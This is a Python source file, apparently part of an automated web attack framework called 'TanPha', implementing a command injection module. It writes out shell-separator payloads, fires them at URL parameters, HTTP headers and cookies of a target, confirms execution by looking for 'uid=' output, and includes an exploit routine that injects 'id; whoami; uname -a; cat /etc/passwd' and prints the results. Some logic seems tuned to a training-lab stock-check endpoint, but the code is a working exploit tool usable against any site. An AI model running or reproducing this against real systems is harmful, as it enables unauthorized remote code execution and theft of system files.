"""Command Injection Module for TanPha V6.4 (Fix auth_checker)."""
import html
import random
import string
from urllib.parse import urlparse, parse_qsl, urlencode, urlunparse

from modules.base import BaseModule
from core.context import TargetContext, Evidence, Finding
from core.verification import VerificationResult, VerificationStatus


class CommandInjectionModule(BaseModule):
    name = "CommandInjection"
    module_id = "cmd"
    version = "6.4 (Fix auth_checker)"
    vulnerability_class = "COMMAND_INJECTION"
    default_impact = "REMOTE_CODE_EXECUTION"
    default_privilege = "SYSTEM"

    COMMON_HEADERS = [
        "User-Agent", "Referer", "X-Forwarded-For", "X-Real-IP",
        "X-Original-URL", "X-Client-IP"
    ]

    CMD_OUTPUT_MARKERS = [
        ("uid=", "gid="),
        ("uid=", "groups="),
        ("USERDOMAIN", "USERNAME"),
        ("nt authority", ""),
    ]

    def __init__(self):
        super().__init__()
        self._auth_checker = None  # Set per-run dari assess()

    def _get_payloads(self, cmd):
        return [
            f"; {cmd}",
            f"| {cmd}",
            f"&& {cmd}",
            f"& {cmd}",
            f"\n{cmd}",
            f"\r\n{cmd}",
            f"$( {cmd} )",
            f"`{cmd}`",
            f";{cmd}",
            f"|{cmd}",
        ]

    def _clean_post_url(self, url):
        p = urlparse(url)
        return urlunparse((p.scheme, p.netloc, p.path, "", "", ""))

    def _send_req(self, context, param, payload, header=None, cookie=None):
        try:
            is_stock = "stock" in (context.target.base_url or "").lower()
            form_headers = {"Content-Type": "application/x-www-form-urlencoded"}
            auth = self._auth_checker

            if header:
                headers = {header: payload, **form_headers}
                if is_stock:
                    data = {"productId": "1", "storeId": "1"}
                    res = context.http_client.request(
                        "POST", self._clean_post_url(context.target.base_url),
                        data=data, headers=headers,
                        auth_checker=auth,
                        bypass_mutation=True, timeout=15,
                    )
                else:
                    res = context.http_client.request(
                        "GET", context.target.base_url, headers=headers,
                        auth_checker=auth,
                        bypass_mutation=True, timeout=15,
                    )
            elif cookie:
                headers = {"Cookie": f"{cookie}={payload}", **form_headers}
                if is_stock:
                    data = {"productId": "1", "storeId": "1"}
                    res = context.http_client.request(
                        "POST", self._clean_post_url(context.target.base_url),
                        data=data, headers=headers,
                        auth_checker=auth,
                        bypass_mutation=True, timeout=15,
                    )
                else:
                    res = context.http_client.request(
                        "GET", context.target.base_url, headers=headers,
                        auth_checker=auth,
                        bypass_mutation=True, timeout=15,
                    )
            elif is_stock:
                data = {"productId": "1", "storeId": "1"}
                data[param] = payload
                res = context.http_client.request(
                    "POST", self._clean_post_url(context.target.base_url),
                    data=data, headers=form_headers,
                    auth_checker=auth,
                    bypass_mutation=True, timeout=15,
                )
            else:
                p = urlparse(context.target.base_url)
                q = dict(parse_qsl(p.query, keep_blank_values=True))
                q[param] = payload
                url = urlunparse(p._replace(query=urlencode(q, safe="")))
                res = context.http_client.request(
                    "GET", url, auth_checker=auth,
                    bypass_mutation=True, timeout=15,
                )
            
            if not res:
                return None
            if res.error:
                print(f"      [!] Request error: {res.error}")
                return None
            if res.retry_reason:
                print(f"      [!] Retry reason: {res.retry_reason}")
                return None
            return res.response if res.response else None
        except Exception as e:
            print(f"      [!] send exception: {e.__class__.__name__}: {e}")
            return None

    def _is_cmd_output(self, text):
        text_lower = text.lower()
        for m1, m2 in self.CMD_OUTPUT_MARKERS:
            if m1.lower() in text_lower:
                if m2 and m2.lower() not in text_lower:
                    continue
                return True
        return False

    def _check_vulnerable(self, context, param, header=None, cookie=None):
        payloads = self._get_payloads("id")

        for payload in payloads:
            r = self._send_req(context, param, payload, header, cookie)
            if not r:
                continue
            text = html.unescape(r.text or "")
            
            if self._is_cmd_output(text):
                print(f"      [+] Payload works: {repr(payload)} (HTTP {r.status_code})")
                return True, payload
        return False, None

    def can_run(self, context: TargetContext) -> bool:
        params = list(context.discovery.parameters or [])
        is_stock = "stock" in (context.target.base_url or "").lower()
        if is_stock:
            for p in ("productId", "storeId"):
                if p not in params:
                    params.append(p)
        elif not params:
            params = ["id", "cmd", "ip", "host"]
        context.discovery.parameters = params
        return True

    def assess(self, context: TargetContext, auth_checker=None) -> list[Evidence]:
        self._auth_checker = auth_checker  # SIMPAN auth_checker
        evidence_pool = []
        is_stock = "stock" in (context.target.base_url or "").lower()

        for param in context.discovery.parameters:
            print(f"      [>] Testing CMD on param '{param}'...")
            vuln, payload = self._check_vulnerable(context, param)
            if vuln:
                print(f"      [!!] CMD CONFIRMED on param '{param}'!")
                evidence_pool.append(Evidence(
                    attempt_id="cmd_param", module_id=self.module_id,
                    module_version=self.version, location=context.target.base_url,
                    parameter=param, outcome="ANOMALY", reason_code="CMD_CONFIRMED",
                    reason_detail=f"Command injection on parameter '{param}'",
                    confidence=0.95, evidence_text="Command Injection Confirmed",
                    assess_payload=payload, baseline_reference="PARAM",
                ))
                return evidence_pool

        if is_stock:
            print("      [-] Stock endpoint: skipping header/cookie tests")
            return evidence_pool

        for hname in self.COMMON_HEADERS:
            print(f"      [>] Testing CMD on header '{hname}'...")
            vuln, payload = self._check_vulnerable(context, hname, header=hname)
            if vuln:
                print(f"      [!!] CMD CONFIRMED on header '{hname}'!")
                evidence_pool.append(Evidence(
                    attempt_id="cmd_header", module_id=self.module_id,
                    module_version=self.version, location=context.target.base_url,
                    parameter=hname, outcome="ANOMALY", reason_code="CMD_CONFIRMED",
                    reason_detail=f"Command injection on header '{hname}'",
                    confidence=0.95, evidence_text="Command Injection Confirmed",
                    assess_payload=payload, baseline_reference="HEADER",
                ))
                return evidence_pool

        for cname in ["session", "PHPSESSID", "token", "user"]:
            print(f"      [>] Testing CMD on cookie '{cname}'...")
            vuln, payload = self._check_vulnerable(context, cname, cookie=cname)
            if vuln:
                print(f"      [!!] CMD CONFIRMED on cookie '{cname}'!")
                evidence_pool.append(Evidence(
                    attempt_id="cmd_cookie", module_id=self.module_id,
                    module_version=self.version, location=context.target.base_url,
                    parameter=cname, outcome="ANOMALY", reason_code="CMD_CONFIRMED",
                    reason_detail=f"Command injection on cookie '{cname}'",
                    confidence=0.95, evidence_text="Command Injection Confirmed",
                    assess_payload=payload, baseline_reference="COOKIE",
                ))
                return evidence_pool

        return evidence_pool

    def verify(self, context: TargetContext, evidence: Evidence, auth_checker=None) -> VerificationResult:
        self._auth_checker = auth_checker
        if evidence.reason_code != "CMD_CONFIRMED":
            return VerificationResult(VerificationStatus.REJECTED, 0.0, "FAILED", "Not vuln")

        param = evidence.parameter
        payload = evidence.assess_payload
        itype = evidence.baseline_reference

        if itype == "PARAM":
            r = self._send_req(context, param, payload)
        elif itype == "HEADER":
            r = self._send_req(context, param, payload, header=param)
        else:
            r = self._send_req(context, param, payload, cookie=param)

        if r:
            text = html.unescape(r.text or "")
            if self._is_cmd_output(text):
                return VerificationResult(
                    status=VerificationStatus.VALIDATED, confidence=0.99,
                    reason_code="CMD_CONFIRMED",
                    reason_detail="Re-verified. uid output present.",
                    verify_payload=payload,
                )
        return VerificationResult(
            status=VerificationStatus.REJECTED, confidence=0.0,
            reason_code="VERIFY_FAILED",
            reason_detail="Marker not found on retest.",
            verify_payload=payload,
        )

    def exploit(self, context: TargetContext, finding: Finding):
        print("\n[***] CMD EXPLOITATION [***]")
        param = finding.parameter
        itype = finding.baseline_reference
        payload_template = finding.assess_payload or "; id"

        prefixes = ["; ", "| ", "&& ", "& ", "\n", "\r\n", "$( ", "`", ";", "|"]
        prefix = "; "
        for p in prefixes:
            if payload_template.startswith(p):
                prefix = p
                break

        cmd = "id; whoami; uname -a; cat /etc/passwd"
        exploit_payload = f"{prefix}{cmd}"

        print(f"[*] Exploit payload: {repr(exploit_payload)}")

        if itype == "PARAM":
            r = self._send_req(context, param, exploit_payload)
        elif itype == "HEADER":
            r = self._send_req(context, param, exploit_payload, header=param)
        else:
            r = self._send_req(context, param, exploit_payload, cookie=param)

        if r:
            text = html.unescape(r.text or "")
            print(f"\n[+] HTTP {r.status_code} - {len(text)} bytes")
            print("\n[+] Output:")
            for line in text.split("\n"):
                stripped = line.strip()
                if any(kw in stripped.lower() for kw in ["uid=", "gid=", "groups=", "root:", "bin/", "linux"]):
                    print(f"    {stripped[:200]}")
